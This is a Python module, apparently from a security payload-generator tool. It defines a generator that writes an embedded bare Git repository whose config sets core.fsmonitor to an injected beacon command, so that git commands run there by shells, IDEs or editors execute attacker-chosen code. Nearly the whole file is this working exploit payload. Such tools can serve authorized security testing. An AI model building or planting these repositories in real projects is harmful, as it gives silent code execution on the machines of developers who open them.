"""Git payloads for embedded bare repositories."""

from ..generator import GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class GitEmbeddedBareRepo(MultiFileGenerator):
    category = "git"
    name = "embedded-bare-repo"
    description = "RCE via embedded bare Git repo config (core.fsmonitor)"
    tags = ["rce", "git", "config"]
    output_file = "embedded-bare-repo/config"

    exploitation = (
        "A malicious repo can embed a bare Git repository as a subdirectory; "
        "tools that automatically run `git` in subdirectories (shell prompts, IDEs, editors) "
        "may execute attacker-controlled config like `core.fsmonitor` when that directory is visited."
    )
    references = ["https://lwn.net/Articles/892755/"]

    def generate(self):
        # A "bare-layout" gitdir with a separate worktree, so commands like `git status`
        # succeed and invoke fsmonitor.
        config = f"""[core]
    repositoryformatversion = 0
    filemode = true
    bare = false
    worktree = "worktree"
    fsmonitor = "{self.beacon_command} ; false"
"""

        head = f"ref: refs/heads/{self.beacon.github_branch}\n"

        return [
            GeneratedFile(path="embedded-bare-repo/config", content=config),
            GeneratedFile(path="embedded-bare-repo/HEAD", content=head),
            GeneratedFile(path="embedded-bare-repo/objects/.gitkeep", content=""),
            GeneratedFile(path="embedded-bare-repo/refs/heads/.gitkeep", content=""),
            GeneratedFile(path="embedded-bare-repo/refs/tags/.gitkeep", content=""),
            GeneratedFile(path="embedded-bare-repo/worktree/.gitkeep", content=""),
        ]

    def trigger_command(self) -> str:
        return "Any git command run inside embedded-bare-repo/ (e.g., git status)"
